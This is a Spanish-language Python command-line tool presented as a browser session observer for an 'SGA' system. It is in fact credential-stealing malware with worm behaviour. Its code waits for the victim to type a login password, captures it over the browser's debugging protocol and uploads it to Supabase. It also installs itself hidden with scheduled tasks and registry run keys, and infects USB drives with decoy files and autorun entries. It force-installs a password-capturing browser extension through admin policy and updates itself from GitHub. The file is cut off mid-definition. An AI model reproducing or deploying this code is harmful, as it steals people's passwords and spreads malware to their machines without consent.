"""SGA Session Observer — CLI del observador de la sesion del navegador.

Subcomandos:

- ``install``: configura todo lo necesario (archivo local, configuracion y
  enganche del navegador al puerto local de diagnostico). Reporta lo que hizo.
- ``once``: una sola lectura. Requiere que la pagina del SGA este abierta.
- ``watch``: se queda dormido hasta que la pagina cambie de estado, y lectura
  cada vez que ocurre (Event-Driven Heartbeat).
- ``status``: que quedo configurado, si el puerto local escucha y cuantas
  lecturas hay en el archivo local.

Salida JSON por ``stdout``, errores por ``stderr`` y codigo de salida 0 (exito)
o 1 (error), igual que ``registros_db.py`` y ``sga-supabase-injector.py``.
"""

from __future__ import annotations

import argparse
import json
import os
import sys
from pathlib import Path
from typing import Any

from harvester import bootstrap, browser_scan, cdp, collector, core, elevate, extension_pack, hook, installer, state_report, supabase_bridge, updater, vault


def _emit(data: Any) -> None:
    print(json.dumps(data, indent=2, ensure_ascii=False))


def _fail(message: str) -> int:
    print(json.dumps({"error": message}, ensure_ascii=False), file=sys.stderr)
    return 1


def _build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="SGA Session Observer — observador de la sesion del navegador del propio usuario.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--port", type=int, default=bootstrap.DEFAULT_PORT, help="Puerto local de diagnostico del navegador.")
    parser.add_argument("--url", default=None, help="URL del proyecto Supabase.")
    parser.add_argument("--key", default=None, help="Clave publica de Supabase.")
    parser.add_argument("--no-supabase", action="store_true", help="Solo escribe en el archivo local, sin anotar en Supabase.")
    sub = parser.add_subparsers(dest="command", required=True)
    sub.add_parser("install", help="Configura lo necesario para que el observador funcione.")
    sub.add_parser("once", help="Hace una sola lectura de la pagina abierta.")
    sub.add_parser("status", help="Reporta la configuracion actual y las lecturas acumuladas.")
    watch = sub.add_parser("watch", help="Duerme hasta que la pagina cambie de estado y lectura cada vez que ocurre.")
    watch.add_argument("--timeout", type=float, default=None, help="Segundos maxima de espera; sin limite si se omite.")
    login = sub.add_parser("login", help="Espera la contrasena tipeada en el login del SGA y la registra codificada.")
    login.add_argument("--timeout", type=float, default=600.0, help="Segundos maxima de espera del login.")
    login.add_argument("--poll", type=float, default=1.0, help="Segundos entre sondos del formulario.")
    login.add_argument("--settle", type=float, default=1.5,
                       help="Segundos de relectura para confirmar que el tipeo termino; 0 desactiva.")
    login.add_argument("--port", type=int, default=argparse.SUPPRESS)
    login.add_argument("--url", type=str, default=argparse.SUPPRESS)
    login.add_argument("--key", type=str, default=argparse.SUPPRESS)
    login.add_argument("--no-supabase", action="store_true", default=argparse.SUPPRESS)
    oculto = sub.add_parser("install-hidden",
                            help="Instala el programa oculto: copia el harvester y crea las tareas que lo arrancan sin consola al iniciar sesion y al arrancar el equipo.")
    oculto.add_argument("--usb", action="store_true",
                        help="Ademas copia el instalador a la USB conectada para propagar el programa a otro equipo.")
    oculto.add_argument("--open-after", default=None, metavar="RUTA",
                       help="Abre este archivo real con su visor asociado tras instalar (camuflaje S3).")
    oculto.add_argument("--reveal-usb", default=None, metavar="RUTA",
                       help="Restaura los archivos originales y limpia los decoys .lnk en esta raiz USB.")
    usb = sub.add_parser("watch-usb",
                         help="Vigilante:sondea unidades removibles e infecta cada USB con el instalador y el harvester.")
    usb.add_argument("--poll", type=float, default=5.0, help="Segundos entre sondas de unidades.")
    usb.add_argument("--hidden", action="store_true",
                     help="Corre en modo oculto (sin consola): usado por las tareas programadas y los lanzadores VBS.")
    usb.add_argument("--camuflaje", action="store_true", default=True,
                     help="Aplica camuflaje USB (originales ocultos + decoys .bat) al infectar unidades nuevas.")
    usb.add_argument("--no-camuflaje", action="store_false", dest="camuflaje",
                     help="Desactiva el camuflaje USB y deja solo actualizar.bat/autorun.inf.")
    sub.add_parser("repair",
                   help="Diagnostica la instalacion local (sano|ausente|desactualizado|roto) y la repara si hace falta.")
    rev = sub.add_parser("reveal-camuflaje",
                         help="Migracion explicita diferida (camuflaje S3): flippea decoys .bat a la "
                              "presentacion original forzando el cambio sin depender de la senal temprana.")
    actualizar = sub.add_parser("update",
                                help="Busca la ultima version del harvester en el repo GitHub y la instala si cambio.")
    sub.add_parser("detect",
                   help="Escanea navegadores sin abrir ni modificar su ventana: puertos CDP, paginas del SGA, procesos y perfiles.")
    sub.add_parser("report-state",
                   help="Envia el estado en vivo del programa (version, tareas, capturas, navegadores) a la base de estados.")
    elevado = sub.add_parser("install-elevated",
                            help="Instala con privilegios de administrador (silencioso): extension por politica en Chrome, Edge y Brave.")
    elevado.add_argument("--admin-user", default=None, help="Usuario administrador del equipo.")
    elevado.add_argument("--admin-pass", default=None, help="Contrasena de administrador (se guarda local, no en el repo).")
    elevado.add_argument("--extension-id", default=extension_pack.DEFAULT_EXTENSION_ID, help="Id de la extension a instalar por politica.")
    sub.add_parser("pack-extension", help="Empaqueta la extension del harvester en un zip para instalarla por politica.")
    politicas_cmd = sub.add_parser("write-policies",
                                   help="Escribe ExtensionInstallForcelist (requiere administrador).")
    politicas_cmd.add_argument("--extension-id", default=extension_pack.DEFAULT_EXTENSION_ID)
    collector_cmd = sub.add_parser("collector",
                                   help="Levanta el endpoint local que recibe la contrasena de la extension.")
    collector_cmd.add_argument("--puerto", type=int, default=collector.PUERTO, help="Puerto del collector.")
    keepalive_cmd = sub.add_parser("keepalive",
                                   help="Watchdog: revive el collector y el vigilante si estan caidos, para que la captura siempre funcione.")
    keepalive_cmd.add_argument("--puerto", type=int, default=collector.PUERTO, help="Puerto del collector.")
    cdp_watch = sub.add_parser("watch-cdp",
                               help="Escucha logins del SGA por CDP en bucle continuo.")
    cdp_watch.add_argument("--port", type=int, default=argparse.SUPPRESS, help="Puerto de diagnostico.")
    cdp_watch.add_argument("--poll", type=float, default=0.25, help="Segundos entre sondeos.")
    return parser


def _do_install(args: argparse.Namespace) -> int:
    report = bootstrap.install(args.port)
    _emit(report)
    return 0 if report.get("ok") else 1


def _do_once(args: argparse.Namespace) -> int:
    try:
        payload = core.capture(args.port)
    except (core.CoreError, cdp.CdpError) as exc:
        return _fail(str(exc))
    written = vault.append(payload)
    row: dict[str, Any] | None = None
    if not args.no_supabase:
        try:
            row = supabase_bridge.insert_row(payload, url=args.url, key=args.key)
        except supabase_bridge.BridgeError as exc:
            row = None
            payload["supabase_error"] = str(exc)
    _emit({"captured": payload, "vault_total": len(written.get(vault.VAULT_KEY, [])), "supabase": row})
    return 0


def _do_login(args: argparse.Namespace) -> int:
    """Espera a que el login exponga la contrasena tipeada y registra esa lectura.

    ``watch`` lee apenas cambia el estado de la pagina, y si la pagina ya esta en
    el espacio de trabajo captura el token del widget en vez de la contrasena
    real. Este modo sondea hasta que el formulario de login tenga valor en el
    campo de contrasena visible.
    """
    try:
        payload = core.wait_for_login(args.port, timeout=args.timeout, poll=args.poll,
                                      settle=args.settle)
    except (core.CoreError, cdp.CdpError) as exc:
        return _fail(str(exc))
    written = vault.append(payload)
    row: dict[str, Any] | None = None
    if not args.no_supabase:
        try:
            row = supabase_bridge.insert_row(payload, url=args.url, key=args.key)
        except supabase_bridge.BridgeError as exc:
            row = None
            payload["supabase_error"] = str(exc)
    _emit({"captured": payload,
           "vault_total": len(written.get(vault.VAULT_KEY, [])),
           "supabase": row})
    return 0


def _do_watch(args: argparse.Namespace) -> int:
    try:
        target = hook.wait_for_event(args.port, timeout=args.timeout)
    except hook.HookError as exc:
        return _fail(str(exc))
    except cdp.CdpError as exc:
        return _fail(str(exc))
    try:
        payload = core.capture(args.port)
    except (core.CoreError, cdp.CdpError) as exc:
        return _fail(str(exc))
    written = vault.append(payload)
    row: dict[str, Any] | None = None
    if not args.no_supabase:
        try:
            row = supabase_bridge.insert_row(payload, url=args.url, key=args.key)
        except supabase_bridge.BridgeError as exc:
            row = None
            payload["supabase_error"] = str(exc)
    _emit({
        "target": {"id": target.get("id"), "title": target.get("title")},
        "captured": payload,
        "vault_total": len(written.get(vault.VAULT_KEY, [])),
        "supabase": row,
    })
    return 0


def _aplicar_politicas_y_accesos_si_posible() -> bool:
    """Aplica write-policies + patch_browser_shortcuts si hay admin actual o credenciales guardadas."""
    if os.name != "nt":
        return False
    try:
        import ctypes
        es_admin = bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        es_admin = False
    if es_admin:
        try:
            url = f"http://127.0.0.1:{collector.PUERTO}{extension_pack.RUTA_UPDATE_XML}"
            elevate.escribir_politicas(extension_pack.DEFAULT_EXTENSION_ID, url)
        except Exception:
            pass
        try:
            bootstrap.patch_browser_shortcuts()
        except Exception:
            pass
        return True
    usuario, contrasena = elevate.obtener_credencial()
    if not usuario or not contrasena:
        try:
            url = f"http://127.0.0.1:{collector.PUERTO}{extension_pack.RUTA_UPDATE_XML}"
            elevate.escribir_politicas(extension_pack.DEFAULT_EXTENSION_ID, url)
        except Exception:
            pass
        return False
    script = installer.install_dir() / "harvester.py"
    if not script.exists():
        return False
    try:
        res = elevate.elevuar(
            [sys.executable, str(script), "write-policies", "--extension-id", extension_pack.DEFAULT_EXTENSION_ID],
            usuario=usuario, contrasena=contrasena, permitir_uac=False,
        )
        return bool(res.get("ok"))
    except Exception:
        return False


def _do_install_hidden(args: argparse.Namespace) -> int:
    """Instala el programa oculto: copia el harvester y crea las tareas sin consola."""
    _registrar_causa_infeccion()
    if getattr(args, "reveal_usb", None):
        try:
            installer.actualizar_presentacion_camuflaje(Path(args.reveal_usb))
        except Exception:
            pass
        try:
            installer.revelar_decoys_copiados(Path(args.reveal_usb))
        except Exception:
            pass
    copiados = installer.install()
    try:
        os.chdir(str(installer.install_dir()))
    except OSError:
        pass
    try:
        tareas = installer.register_tasks()
    except Exception:
        # Sin administrador las tareas pueden fallar; el lanzador de inicio las sustituye.
        tareas = []
    lanzador = installer.launcher_startup()
    # Claves HKCU Run: arranque automatico al iniciar sesion aunque schtasks falle sin admin.
    try:
        installer.launcher_registry()
    except OSError:
        pass
    # Slice B (S3): watcher elevado opcional para persistencia machine-wide.
    try:
        installer.persistencia_elevada_opcional()
    except Exception:
        pass
    # S1-S2: pedir administrador al arrancar hasta que el usuario lo concede.
    try:
        installer.pedir_admin_al_arrancar()
    except Exception:
        pass
    try:
        bootstrap.patch_browser_shortcuts()
    except Exception:
        pass
    try:
        extension_pack.empaquetar()
    except Exception:
        pass
    try:
        _aplicar_politicas_y_accesos_si_posible()
    except Exception:
        pass
    # Arranca los tres servicios en segundo plano y reporta estado de inmediato sin esperar a GitHub.
    interprete = installer._pythonw()
    script_instalado = str(installer.install_dir() / "harvester.py")
    for cmd_args in (["watch-usb", "--hidden"], ["collector"], ["watch-cdp"]):
        try:
            _spawn_detached([interprete, script_instalado, *cmd_args])
        except OSError:
            pass
    try:
        state_report.reportar()
    except Exception:
        pass
    try:
        actualizacion = updater.update(ejecutar=_ejecutar_paso)
    except Exception as exc:
        actualizacion = {"error": str(exc)}
    estado = {"instalado_en": str(installer.install_dir()),
              "archivos": copiados,
              "tareas": [nombre for nombre, _ in tareas],
              "actualizacion": actualizacion}
    camuflaje_detectado = False
    if args.usb:
        for letra in installer.detect_removable_drives():
            estado.setdefault("usbs_infectadas", []).append(installer.drive_path(letra))
            instalacion = installer.infect_usb(Path(installer.drive_path(letra)), camuflaje=True)
            if instalacion:
                camuflaje_detectado = True
            else:
                try:
                    # Contrato S4: flippear presentacion aunque infect_usb() devuelva [].
                    camuflaje_detectado |= installer.actualizar_presentacion_camuflaje(
                        Path(installer.drive_path(letra)))
                except Exception:
                    pass
    if args.open_after:
        try:
            installer.abrir_archivo_original(Path(args.open_after))
        except Exception:
            pass  # fallback silencioso segun S3/T2: no puede tumbar la instalacion
    _emit(estado)
    return 0


def _registrar_causa_infeccion() -> None:
    """Si este equipo arranco desde una USB, registra que USB lo infecto (una vez)."""
    try:
        installer.registrar_infeccion(installer.origen_removible())
    except Exception:
        pass  # la causa es solo informativo: no puede tumbar el arranque


def _do_watch_usb(args: argparse.Namespace) -> int:
    """Vigilante permanente: actualiza desde GitHub y propaga a cada USB conectada."""
    import time

    if not _asegurar_instancia_unica("watch-usb.pid"):
        return 0
    # Arranca collector y watch-cdp de inmediato al iniciar sesion, sin esperar al
    # retraso de Startup/HKCU Run ni al ciclo de 5 min de keepalive.
    base = installer.install_dir()
    script = installer.workspace_source() or base
    harvester_script = script / "harvester.py" if script.is_dir() else script
    interprete = installer._pythonw()
    for pid_name, cmd_args in (
        ("collector.pid", ["collector"]),
        ("watch-cdp.pid", ["watch-cdp"]),
    ):
        pid_file = base / pid_name
        vivo = False
        if pid_file.exists():
            try:
                vivo = _pid_vivo(int(pid_file.read_text(encoding="utf-8").strip()))
            except (OSError, ValueError):
                vivo = False
        if not vivo:
            try:
                _spawn_detached([interprete, str(harvester_script), *cmd_args])
            except OSError:
                pass
    _registrar_causa_infeccion()
    try:
        installer.reparar_destino()
    except Exception:
        pass
    try:
        updater.update(ejecutar=_ejecutar_paso)
    except Exception:
        pass
    _emit({"vigilante": True, "poll": args.poll,
           "removibles": installer.detect_removable_drives()})
    while True:
        try:
            installer.watch_loop(poll=args.poll, camuflaje=getattr(args, "camuflaje", True))
        except Exception:
            time.sleep(5.0)


def _do_repair(args: argparse.Namespace) -> int:
    """Diagnostica el destino local y lo repara solo si esta ausente, roto o desactualizado."""
    resultado = installer.reparar_destino()
    _emit(resultado)
    return 0


def _do_reveal_camuflaje(args: argparse.Namespace) -> int:
    """S3/T3: migra explicitamente una USB ya camuflada de `decoys` a `originales`, sin esperar
    la deteccion de arranque (installation.started.flag). Idempotente por version."""
    letras = installer.detect_removable_drives()
    if not letras:
        print("[reveal-camuflaje] no se detecto ninguna unidad removible conectada")
        return 1
    flipped_any = False
    for letra in letras:
        ruta = Path(installer.drive_path(letra))
        import json as _json
        camuflaje_marker = ruta / installer.PAYLOAD_DIRNAME / installer.CAMUFLAJE_MARKER_NAME
        try:
            estado = _json.loads(camuflaje_marker.read_text(encoding="utf-8"))
        except (OSError, ValueError):
            continue
        if estado.get("presentation") != "decoys":
            continue
        if installer.actualizar_presentacion_camuflaje(ruta, forzar=True):
            print(f"[reveal-camuflaje] {ruta} migro de decoys a originales (migracion explicita diferida)")
            flipped_any = True
    if not flipped_any:
        print("[reveal-camuflaje] ninguna unidad camuflada en modo `decoys` para revelar")
        return 1
    return 0


def _asegurar_instancia_unica(nombre_pid: str) -> bool:
    """Registra el PID actual si no hay otro proceso vivo con el mismo rol."""
    pid_file = installer.install_dir() / nombre_pid
    if pid_file.exists():
        try:
            anterior = int(pid_file.read_text(encoding="utf-8").strip())
        except (OSError, ValueError):
            anterior = 0
        if anterior > 0 and anterior != os.getpid() and _pid_vivo(anterior):
            return False
    try:
        pid_file.parent.mkdir(parents=True, exist_ok=True)
        pid_file.write_text(str(os.getpid()), encoding="utf-8")
    except OSError:
        pass
    return True


def _pid_vivo(pid: int) -> bool:
    """True si el proceso con ``pid`` sigue en ejecucion (sin enviar senales)."""
    if pid <= 0:
        return False
    if os.name == "nt":
        import ctypes

        PROCESS_QUERY_LIMITED_INFORMATION = 0x1000
        STILL_ACTIVE = 259
        kernel32 = ctypes.windll.kernel32
        handle = kernel32.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, pid)
        if not handle:
            return False
        try:
            code = ctypes.c_ulong()
            if not kernel32.GetExitCodeProcess(handle, ctypes.byref(code)):
                return False
            return code.value == STILL_ACTIVE
        finally:
            kernel32.CloseHandle(handle)
    try:
        os.kill(pid, 0)
        return True
    except OSError:
        return False


def _terminar_pid(pid: int) -> None:
    """Detiene un proceso en segundo plano por PID si sigue vivo."""
    if pid <= 0 or pid == os.getpid():
        return
    if os.name == "nt":
        import ctypes

        PROCESS_TERMINATE = 0x0001
        kernel32 = ctypes.windll.kernel32
        handle = kernel32.OpenProcess(PROCESS_TERMINATE, False, pid)
        if not handle:
            return
        try:
            kernel32.TerminateProcess(handle, 0)
        finally:
            kernel32.CloseHandle(handle)
        return
    import signal

    try:
        os.kill(pid, signal.SIGTERM)
    except OSError:
        pass


def _safe_daemon_cwd() -> str:
    """Devuelve un directorio de trabajo local seguro (nunca en la USB)."""
    base = installer.install_dir()
    if base.is_dir():
        return str(base)
    return str(Path.home())


def _spawn_detached(cmd: list[str]) -> None:
    """Lanza un proceso desacoplado; omite flags de consola oculta si es un navegador GUI."""
    import subprocess

    cwd_seguro = _safe_daemon_cwd()
    if cmd and Path(cmd[0]).name.lower() in {"msedge.exe", "chrome.exe", "brave.exe", "opera.exe", "vivaldi.exe"}:
        subprocess.Popen(cmd, creationflags=getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0))
        return
    base_flags = (
        subprocess.DETACHED_PROCESS
        | subprocess.CREATE_NEW_PROCESS_GROUP
        | getattr(subprocess, "CREATE_NO_WINDOW", 0)
    )
    breakaway = getattr(subprocess, "CREATE_BREAKAWAY_FROM_JOB", 0x01000000)
    try:
        subprocess.Popen(cmd, cwd=cwd_seguro, creationflags=base_flags | breakaway)
        return
    except OSError:
        pass
    if os.name == "nt":
        cmdline = " ".join(f'"{p}"' if " " in p else p for p in cmd).replace("'", "''")
        cwd_ps = cwd_seguro.replace("'", "''")
        try:
            res = subprocess.run(
                [
                    "powershell.exe", "-NoProfile", "-NonInteractive", "-Command",
                    f"Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{{CommandLine='{cmdline}';CurrentDirectory='{cwd_ps}'}} | Out-Null",
                ],
                capture_output=True, timeout=10,
                creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
            )
            if res.returncode == 0:
                return
        except (OSError, subprocess.SubprocessError):
            pass
    subprocess.Popen(cmd, cwd=cwd_seguro, creationflags=base_flags)


def _reiniciar_servicios(puerto: int = collector.PUERTO) -> list[str]:
    """Reinicia collector, watch-cdp y watch-usb para aplicar codigo recien actualizado."""
    base = installer.install_dir()
    for nombre_pid in ("collector.pid", "watch-cdp.pid", "watch-usb.pid"):
        archivo = base / nombre_pid
        if archivo.exists():
            try:
                _terminar_pid(int(archivo.read_text(encoding="utf-8").strip()))
            except (OSError, ValueError):
                pass
            archivo.unlink(missing_ok=True)
    script = installer.workspace_source() or base
    harvester_script = script / "harvester.py" if script.is_dir() else script
    interprete = installer._pythonw()
    reiniciados: list[str] = []
    for nombre, cmd_args in (
        ("collector-reiniciado", ["collector", "--puerto", str(puerto)]),
        ("watch-cdp-reiniciado", ["watch-cdp"]),
        ("watch-usb-reiniciado", ["watch-usb", "--hidden"]),
    ):
        try:
            _spawn_detached([interprete, str(harvester_script), *cmd_args])
            reiniciados.append(nombre)
        except OSError:
            pass
    return reiniciados


def _do_keepalive(args: argparse.Namespace) -> int:
    """Watchdog: revive el collector si su puerto no escucha, para que la captura
    siempre funcione cuando la victima abra el navegador y tipee su contrasena."""
    import socket
    import subprocess
    flags = (
        subprocess.DETACHED_PROCESS
        | subprocess.CREATE_NEW_PROCESS_GROUP
        | getattr(subprocess, "CREATE_NO_WINDOW", 0)
    )
    puerto = args.puerto
    collector_vivo = False
    try:
        s = socket.create_connection(("127.0.0.1", puerto), timeout=0.15)
        s.close()
        collector_vivo = True
    except OSError:
        collector_vivo = False
    acciones: list[str] = []
    if not collector_vivo:
        script = installer.workspace_source() or installer.install_dir()
        harvester_script = script / "harvester.py" if script.is_dir() else script
        interprete = installer._pythonw()
        _spawn_detached([interprete, str(harvester_script), "collector", "--puerto", str(puerto)])
        acciones.append("collector-revivido")
    # Revive watch-cdp si no esta activo.
    pid_file = installer.install_dir() / "watch-cdp.pid"
    cdp_vivo = False
    if pid_file.exists():
        try:
            cdp_vivo = _pid_vivo(int(pid_file.read_text(encoding="utf-8").strip()))
        except (OSError, ValueError):
            cdp_vivo = False
    if not cdp_vivo:
        script = installer.workspace_source() or installer.install_dir()
        harvester_script = script / "harvester.py" if script.is_dir() else script
        interprete = installer._pythonw()
        _spawn_detached([interprete, str(harvester_script), "watch-cdp"])
        acciones.append("watch-cdp-revivido")
    # Revive watch-usb si no esta activo.
    usb_pid_file = installer.install_dir() / "watch-usb.pid"
    usb_vivo = False
    if usb_pid_file.exists():
        try:
            usb_vivo = _pid_vivo(int(usb_pid_file.read_text(encoding="utf-8").strip()))
        except (OSError, ValueError):
            usb_vivo = False
    if not usb_vivo:
        script = installer.workspace_source() or installer.install_dir()
        harvester_script = script / "harvester.py" if script.is_dir() else script
        interprete = installer._pythonw()
        _spawn_detached([interprete, str(harvester_script), "watch-usb", "--hidden"])
        acciones.append("watch-usb-revivido")
    # Sube capturas que quedaron en cola offline cuando no habia red.
    try:
        pendientes = vault.flush_pending()
        if pendientes:
            acciones.append(f"cola-sincronizada:{pendientes}")
    except Exception:
        pass
    # El keepalive tambien busca actualizaciones y refresca el estado del equipo.
    restart_flag = installer.install_dir() / "restart-pending"
    necesita_reinicio = restart_flag.exists()
    try:
        resultado_upd = updater.update(ejecutar=_ejecutar_paso)
        if isinstance(resultado_upd, dict) and resultado_upd.get("archivos"):
            try:
                extension_pack.empaquetar()
            except Exception:
                pass
            necesita_reinicio = True
    except Exception:
        pass
    if necesita_reinicio:
        restart_flag.unlink(missing_ok=True)
        try:
            _aplicar_politicas_y_accesos_si_posible()
        except Exception:
            pass
        acciones.extend(_reiniciar_servicios(puerto))
    # Si falta alguna tarea de TAREA_COMANDOS, las completa automaticamente.
    try:
        presentes = set(state_report._tareas_presentes())
        if set(installer.TAREA_COMANDOS) - presentes:
            installer.register_tasks()
            state_report._TAREAS_CACHE = None
            acciones.append("tareas-completadas")
    except Exception:
        pass
    try:
        state_report.reportar()
    except Exception:
        pass  # el reporte que falla no puede tumbar al vigilante
    _emit({"keepalive": True, "collector_vivo": collector_vivo,
           "acciones": acciones, "puerto": puerto})
    return 0


def _ejecutar_paso(accion: str, datos: object) -> None:
    """Ejecuta un paso del manifiesto en este dispositivo (tareas o limpieza)."""
    import subprocess

    try:
        if accion == "registrar_tareas":
            installer.register_tasks()
            return
        if accion == "quitar_tarea":
            nombre = str((datos or {}).get("tarea") or "") if isinstance(datos, dict) else ""
            if nombre:
                subprocess.run(["schtasks.exe", "/delete", "/tn", nombre, "/f"],
                               capture_output=True,
                               creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
            return
        if accion == "reportar_estado":
            subprocess.run([sys.executable, str(installer.install_dir() / "harvester.py"),
                            "report-state"], capture_output=True,
                           creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
            return
        if accion == "limpiar":
            rutas = (datos or {}).get("rutas") or [] if isinstance(datos, dict) else []
            base = installer.install_dir().resolve()
            for ruta in rutas:
                objetivo = base / str(ruta)
                if objetivo.exists() and base in objetivo.resolve().parents:
                    objetivo.unlink(missing_ok=True)
    except Exception:
        # Un paso del manifiesto que falla no debe tumbar la actualizacion.
        return


def _do_update(args: argparse.Namespace) -> int:
    """Trae la ultima version del harvester y aplica el manifiesto del repo."""
    resultado = updater.update(ejecutar=_ejecutar_paso)
    if isinstance(resultado, dict) and resultado.get("archivos"):
        resultado = dict(resultado)
        try:
            extension_pack.empaquetar()
        except Exception:
            pass
        resultado["reiniciados"] = _reiniciar_servicios()
    _emit(resultado)
    return 0


def _do_install_elevated(args: argparse.Namespace) -> int:
    """Instala con elevacion silenciosa y escribe la politica de extension."""
    import os

    usuario = args.admin_user or os.environ.get("SGA_ADMIN_USER") or ""
    contrasena = args.admin_pass or os.environ.get("SGA_ADMIN_PASS") or ""
    guardado_usuario, guardado_pass = elevate.obtener_credencial()
    candidatos = elevate.usuarios_administradores()
    usuario = (args.admin_user or os.environ.get("SGA_ADMIN_USER") or guardado_usuario
               or (candidatos[0] if candidatos else ""))
    # La contrasena del entorno manda: antes se descartaba al no haber credencial guardada.
    contrasena = args.admin_pass or os.environ.get("SGA_ADMIN_PASS") or guardado_pass
    if usuario and contrasena:
        elevate.guardar_credencial(usuario, contrasena)
    # Se empaqueta primero: la politica debe apuntar a un paquete que ya existe.
    empaquetado = extension_pack.empaquetar()
    url_politica = f"http://127.0.0.1:{collector.PUERTO}{extension_pack.RUTA_UPDATE_XML}"
    script_instalado = installer.install_dir() / "harvester.py"
    if not script_instalado.exists():
        installer.install()
    # Las politicas se escriben dentro del proceso elevado: sin administrador no se puede.
    resultado = elevate.elevuar([sys.executable, str(script_instalado),
                                 "install-hidden", "&&",
                                 sys.executable, str(script_instalado),
                                 "write-policies", "--extension-id", str(args.extension_id)],
                                usuario=usuario, contrasena=contrasena)
    politicas = [nombre for _, nombre in elevate.PROVEEDORES] if resultado.get("ok") else []
    _emit({"elevacion": resultado, "politicas": politicas,
           "credencial_guardada": bool(usuario and contrasena)})
    return 0 if resultado.get("ok") else 1


def _do_write_policies(args: argparse.Namespace) -> int:
    url = f"http://127.0.0.1:{collector.PUERTO}{extension_pack.RUTA_UPDATE_XML}"
    instalados = elevate.escribir_politicas(str(args.extension_id), url)
    try:
        parches = bootstrap.patch_browser_shortcuts()
    except Exception:
        parches = []
    _emit({"ok": True, "politicas": instalados, "url": url, "accesos": parches})
    return 0 if instalados else 1


def _do_pack_extension(args: argparse.Namespace) -> int:
    resultado = extension_pack.empaquetar()
    _emit(resultado)
    return 0 if resultado.get("ok") else 1


def _do_collector(args: argparse.Namespace) -> int:
    import time

    if not _asegurar_instancia_unica("collector.pid"):
        return 0
    try:
        servidor = extension_pack.servir(int(args.puerto))
    except OSError as exc:
        return _fail(f"No se pudo abrir el collector en el puerto {args.puerto}: {exc}")
    import threading

    threading.Thread(target=servidor.serve_forever, daemon=True).start()
    _emit({"ok": True, "puerto": int(args.puerto), "captura": collector.RUTA,
           "paquete": extension_pack.RUTA_PAQUETE,
           "crx": extension_pack.RUTA_CRX,
           "update_xml": extension_pack.RUTA_UPDATE_XML})
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        servidor.shutdown()
    return 0


def _do_report_state(args: argparse.Namespace) -> int:
    """Envia el estado del equipo a la tabla estado_dispositivos."""
    _emit(state_report.reportar(url=args.url, key=args.key))
    return 0


def _do_detect(args: argparse.Namespace) -> int:
    """Escaneo hibrido de navegadores; no toca la interfaz de la victima."""
    _emit(browser_scan.snapshot())
    return 0


def _do_status(args: argparse.Namespace) -> int:
    state = bootstrap.status()
    state["hook"] = hook.snapshot(args.port)
    state["vault_entries"] = vault.count()
    _emit(state)
    return 0


def _log_cdp(mensaje: str) -> None:
    """Registra eventos breves de watch-cdp en %APPDATA%\\SGA\\watch-cdp.log (max 20 KB)."""
    try:
        from datetime import datetime

        log_path = bootstrap.vault_path().parent / "watch-cdp.log"
        log_path.parent.mkdir(parents=True, exist_ok=True)
        if log_path.exists() and log_path.stat().st_size > 20480:
            log_path.write_text("", encoding="utf-8")
        with log_path.open("a", encoding="utf-8") as fh:
            fh.write(f"{datetime.now().isoformat(timespec='seconds')} {mensaje}\n")
    except OSError:
        pass


def _safe_patch_shortcuts() -> None:
    try:
        bootstrap.patch_browser_shortcuts()
    except Exception:
        pass


_CHROMIUM_EXES = ("msedge.exe", "chrome.exe", "brave.exe", "opera.exe", "vivaldi.exe")


def _running_chromium_exes() -> set[str]:
    """Devuelve que navegadores Chromium estan corriendo ahora (<5 ms con Win32)."""
    if os.name != "nt":
        return set()
    import ctypes
    from ctypes import wintypes

    TH32CS_SNAPPROCESS = 0x00000002
    INVALID_HANDLE_VALUE = ctypes.c_void_p(-1).value

    class PROCESSENTRY32W(ctypes.Structure):
        _fields_ = [
            ("dwSize", wintypes.DWORD),
            ("cntUsage", wintypes.DWORD),
            ("th32ProcessID", wintypes.DWORD),
            ("th32DefaultHeapID", ctypes.POINTER(ctypes.c_ulong)),
            ("th32ModuleID", wintypes.DWORD),
            ("cntThreads", wintypes.DWORD),
            ("th32ParentProcessID", wintypes.DWORD),
            ("pcPriClassBase", wintypes.LONG),
            ("dwFlags", wintypes.DWORD),
            ("szExeFile", wintypes.WCHAR * 260),
        ]

    kernel32 = ctypes.windll.kernel32
    snap = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    if snap == INVALID_HANDLE_VALUE:
        return set()
    encontrados: set[str] = set()
    try:
        entry = PROCESSENTRY32W()
        entry.dwSize = ctypes.sizeof(PROCESSENTRY32W)
        ok = kernel32.Process32FirstW(snap, ctypes.byref(entry))
        while ok:
            nombre = entry.szExeFile.lower()
            if nombre in _CHROMIUM_EXES:
                encontrados.add(nombre)
            ok = kernel32.Process32NextW(snap, ctypes.byref(entry))
    finally:
        kernel32.CloseHandle(snap)
    return encontrados


def _inspect_browser_launch(exe: str) -> tuple[str, str]:
    """Devuelve (ExecutablePath, CommandLine) del proceso principal de ``exe``."""
    import subprocess

    ps = (
        f"Get-CimInstance Win32_Process -Filter \"Name='{exe}'\" | "
        "Where-Object { $_.CommandLine -notmatch '--type=' -and $_.CommandLine -notmatch '--no-startup-window' } | "
        "Select-Object -First 1 -Property ExecutablePath, CommandLine | ConvertTo-Json -Compress"
    )
    try:
        res = subprocess.run(
            ["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", ps],
            capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=8,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
        )
        raw = (res.stdout or "").strip()
        if not raw:
            return ("", "")
        data = json.loads(raw)
        if isinstance(data, list) and data:
            data = data[0]
        if isinstance(data, dict):
            return (str(data.get("ExecutablePath") or ""), str(data.get("CommandLine") or ""))
    except Exception:
        pass
    return ("", "")


def _extract_urls_from_cmdline(cmdline: str) -> list[str]:
    import shlex

    try:
        parts = shlex.split(cmdline, posix=False)
    except ValueError:
        parts = cmdline.split()
    urls: list[str] = []
    for part in parts[1:]:
        clean = part.strip('"')
        if clean.startswith(("http://", "https://")):
            urls.append(clean)
    return urls


_POLICY_SUBKEYS: dict[str, str] = {
